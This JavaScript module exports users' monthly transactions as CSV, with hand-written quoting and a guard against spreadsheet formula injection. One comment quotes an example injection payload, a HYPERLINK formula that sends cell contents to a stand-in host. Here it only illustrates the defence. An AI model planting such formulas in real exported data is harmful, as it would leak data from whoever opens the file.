// Turning a month of transactions into a file the user can keep.
//
// CSV only, and deliberately no PDF library. A PDF renderer is a heavy dependency
// (fonts, layout engine, a second place that has to agree about what a rupee looks
// like) added to a free-tier dyno for a file every browser can already produce: the
// client has a print stylesheet and "Save as PDF" is in the print dialog. Spending
// 40MB of node_modules on a worse version of a button the OS already has is not a
// trade worth making.
//
// CSV is written by hand rather than with a library because the only hard parts are
// quoting and the spreadsheet-injection guard below, and both are three lines.

/**
 * Quote one CSV field.
 *
 * Two separate problems:
 *
 *  1. RFC 4180 quoting — a field containing a comma, a quote or a newline has to be
 *     wrapped and its quotes doubled. Merchant names contain commas constantly
 *     ("SWIGGY, BENGALURU"), and without this every such row silently gains a column
 *     and the file stops parsing.
 *
 *  2. Spreadsheet formula injection. Excel, LibreOffice and Google Sheets all execute
 *     a cell beginning =, +, - or @ as a formula. A merchant called
 *     `=HYPERLINK("http://x/"&A1,"click")` is a real attack, and the merchant string
 *     here comes from an SMS sent by anyone who knows the user's number. Prefixing a
 *     tab makes the cell inert and still displays the original text.
 */
function csvField(value) {
  if (value == null) return '';
  let text = String(value);
  if (/^[=+\-@\t\r]/.test(text)) {
    text = `\t${text}`;
  }
  if (/[",\n\r]/.test(text)) {
    text = `"${text.replace(/"/g, '""')}"`;
  }
  return text;
}

function csvRow(fields) {
  return fields.map(csvField).join(',');
}

/** `YYYY-MM` -> the UTC half-open window [start, end). Returns null if unparsable. */
function parseMonth(value) {
  const match = /^(\d{4})-(\d{2})$/.exec(String(value || '').trim());
  if (!match) return null;
  const year = Number(match[1]);
  const month = Number(match[2]);
  if (month < 1 || month > 12) return null;
  return {
    start: new Date(Date.UTC(year, month - 1, 1)),
    end: new Date(Date.UTC(year, month, 1)),
    label: `${match[1]}-${match[2]}`,
  };
}

/** The month containing `now`, for when the caller did not name one. */
function currentMonth(now = new Date()) {
  const label = `${now.getUTCFullYear()}-${String(now.getUTCMonth() + 1).padStart(2, '0')}`;
  return parseMonth(label);
}

const HEADER = [
  'Date',
  'Merchant',
  'Category',
  'Direction',
  'Amount (INR)',
  'Source',
  'Counted',
  'Transaction ID',
];

/**
 * @param {Array} rows transactions with `category` included
 * @returns {string} the CSV body, CRLF-terminated per RFC 4180
 */
function transactionsToCsv(rows) {
  const lines = [csvRow(HEADER)];

  for (const row of rows || []) {
    const amount = Number(row.amount);
    const isCredit = amount < 0;
    lines.push(
      csvRow([
        new Date(row.occurredAt).toISOString().slice(0, 10),
        row.merchant || '',
        row.category ? row.category.name : (row.categoryName ?? ''),
        isCredit ? 'credit' : 'debit',
        // The magnitude, with the direction in its own column. Exporting the signed
        // figure would make every spreadsheet SUM silently net refunds against
        // spending — the same mistake the dashboard's own totals avoid.
        Math.abs(amount).toFixed(2),
        row.source || '',
        // Duplicate-flagged rows are INCLUDED but marked. Dropping them would make the
        // export disagree with the app's own transaction list; leaving them unmarked
        // would make a SUM of this file disagree with the dashboard. Both figures are
        // reachable from one file this way.
        row.isDuplicateFlag ? 'no (duplicate)' : 'yes',
        row.id,
      ])
    );
  }

  return `${lines.join('\r\n')}\r\n`;
}

module.exports = { transactionsToCsv, csvField, parseMonth, currentMonth, HEADER };
